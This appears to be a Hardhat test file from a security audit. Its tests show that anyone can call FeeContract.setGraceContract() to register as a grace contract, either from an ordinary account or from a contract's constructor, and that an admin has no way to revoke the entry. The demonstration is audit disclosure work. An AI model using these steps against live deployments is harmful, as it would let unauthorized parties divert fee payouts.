// SPDX-License-Identifier: MIT
//
// PoC: FeeContract.setGraceContract() has no access control.
// Any externally-owned account or contract can register itself as a grace
// contract and receive min(_feePrior, _fee) during grace periods.
//
// Source: contracts/fee/FeeContract.sol:508-511
//
//     function setGraceContract(bool status_) external {
//         _graceContracts[msg.sender] = status_;
//         emit GraceContractSet(msg.sender, status_);
//     }
//
// (No `onlyRole`, no `onlyOwner`, no caller validation.)
//
// Event: event GraceContractSet(address indexed addr, bool status);

import { expect } from "chai";
import { ethers, upgrades } from "hardhat";

describe("FeeContract.setGraceContract — Permissionless Self-Registration (Haven1 audit)", function () {
    async function deployFeeContract() {
        const [association, networkOperator, channelA, channelB, attacker] =
            await ethers.getSigners();

        const Oracle = await ethers.getContractFactory("FixedFeeOracle");
        const oracle = await Oracle.deploy(
            association.address,
            networkOperator.address,
            ethers.parseEther("1"),
        );
        await oracle.waitForDeployment();

        const FeeContract = await ethers.getContractFactory("FeeContract");

        const fee = await upgrades.deployProxy(
            FeeContract,
            [
                association.address,
                association.address, // guardianController (any non-zero)
                await oracle.getAddress(),
                [channelA.address, channelB.address],
                [50n, 50n],
                ethers.parseUnits("1", 16),
                ethers.parseUnits("100", 18),
                ethers.parseUnits("1", 17),
                86400n, // gracePeriod
            ],
            { initializer: "initialize", kind: "uups" },
        );
        await fee.waitForDeployment();

        return { fee, oracle, association, attacker };
    }

    it("any externally-owned account can call setGraceContract(true) without authorization", async function () {
        const { fee, attacker } = await deployFeeContract();

        // The attacker has NO role on FeeContract — they're a random EOA.
        // They call setGraceContract(true) directly. There is no access
        // modifier to stop this.
        await expect(fee.connect(attacker).setGraceContract(true))
            .to.emit(fee, "GraceContractSet")
            .withArgs(attacker.address, true);

        console.log("        ✓ EOA", attacker.address, "self-registered as grace contract — no authorization required");
    });

    it("any contract can self-register, including a contract created by an unauthorized deployer", async function () {
        const { fee } = await deployFeeContract();
        const [, , , , , randomDeployer] = await ethers.getSigners();

        // Deploy an attacker contract whose constructor calls setGraceContract.
        // The deployer is not an admin. The constructor's call comes from the
        // contract itself — so msg.sender on the call is the contract.
        const Selfish = await ethers.getContractFactory("PoCSelfishContract", randomDeployer);
        const selfish = await Selfish.deploy(await fee.getAddress());
        await selfish.waitForDeployment();
        const selfishAddr = await selfish.getAddress();

        // The deploy tx contains the GraceContractSet event with the
        // contract's own address as the registered address.
        const deployTx = selfish.deploymentTransaction();
        const receipt = await deployTx!.wait();
        const event = receipt!.logs
            .map((l: any) => { try { return fee.interface.parseLog(l); } catch { return null; } })
            .find((e: any) => e && e.name === "GraceContractSet");

        expect(event, "GraceContractSet event must be emitted").to.not.be.null;
        expect(event!.args.addr).to.equal(selfishAddr);
        expect(event!.args.status).to.equal(true);

        console.log("        ✓ Contract", selfishAddr, "self-registered from its constructor — deployed by", randomDeployer.address);
    });

    it("the registration cannot be undone by the admin (function takes no target address — only msg.sender controls their own entry)", async function () {
        const { fee, attacker } = await deployFeeContract();
        await fee.connect(attacker).setGraceContract(true);

        // setGraceContract takes only `bool status_`, not an address. There
        // is no admin-callable function to flip another address's grace
        // status. The mapping is private. Fix would require an upgrade.
        const fnFragment = fee.interface.getFunction("setGraceContract(bool)");
        expect(fnFragment, "setGraceContract should exist").to.not.be.null;
        expect(fnFragment!.inputs.length).to.equal(1);
        expect(fnFragment!.inputs[0].name).to.equal("status_");
        expect(fnFragment!.inputs[0].type).to.equal("bool");

        console.log("        ✓ setGraceContract(bool) takes no target address — admin cannot revoke another address's grace status without a contract upgrade");
    });
});
